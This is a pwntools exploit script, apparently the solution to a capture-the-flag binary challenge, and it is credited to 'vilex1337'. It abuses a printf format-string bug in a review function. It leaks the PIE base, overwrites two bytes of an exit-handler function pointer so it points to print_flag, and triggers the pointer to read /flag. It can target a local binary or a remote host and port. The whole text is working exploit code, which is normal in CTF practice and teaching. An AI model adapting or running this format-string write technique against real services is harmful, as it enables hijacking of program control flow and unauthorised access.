#!/usr/bin/env python3
from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py              run against ./chall
# python3 solve.py HOST PORT    run against a remote copy

context.binary = exe = ELF("./chall", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

# leave_review: printf(user_buf) => format string.
#   the buffer starts at %6$, an address at buffer offset 16 is %8$
# menu option 3 calls the pointer exit_handler (base+0x4010), default normal_exit (base+0x1450)
# print_flag (base+0x1570) prints /flag
LEAK_IDX      = 25          # %25$p leaks the return address of leave_review = base + 0x1325
LEAK_OFF      = 0x1325
PRINT_FLAG    = 0x1570
EXIT_HANDLER  = 0x4010

def main():
    p = conn()

    # Stage 1: leak PIE base
    p.sendlineafter(b'> ', b'2')
    p.sendlineafter(b'Your review: ', f'%{LEAK_IDX}$p'.encode())
    p.recvuntil(b'Preview: ')
    leak = int(p.recvline().strip(), 16)
    base = leak - LEAK_OFF
    log.info(f'leak = {hex(leak)}')
    log.info(f'base = {hex(base)}')
    assert base & 0xfff == 0, f'base not page aligned: {hex(base)}'

    print_flag   = base + PRINT_FLAG
    exit_handler = base + EXIT_HANDLER

    # Stage 2: overwrite the low 2 bytes of exit_handler => print_flag
    # (bits 12-15 are random, so the value comes from the leak)
    fmt = f'%{print_flag & 0xffff}c%8$hn'.encode()
    fmt = fmt.ljust(16, b'a')          # address lands at buffer offset 16 => %8$
    payload = fmt + p64(exit_handler)
    assert len(payload) <= 0x7f, f'payload too long: {len(payload)}'
    p.sendlineafter(b'> ', b'2')
    p.sendlineafter(b'Your review: ', payload)

    # Stage 3: option 3 calls exit_handler == print_flag
    p.sendlineafter(b'> ', b'3')
    print(p.recvall(timeout=5).decode(errors='replace'))

if __name__ == '__main__':
    main()
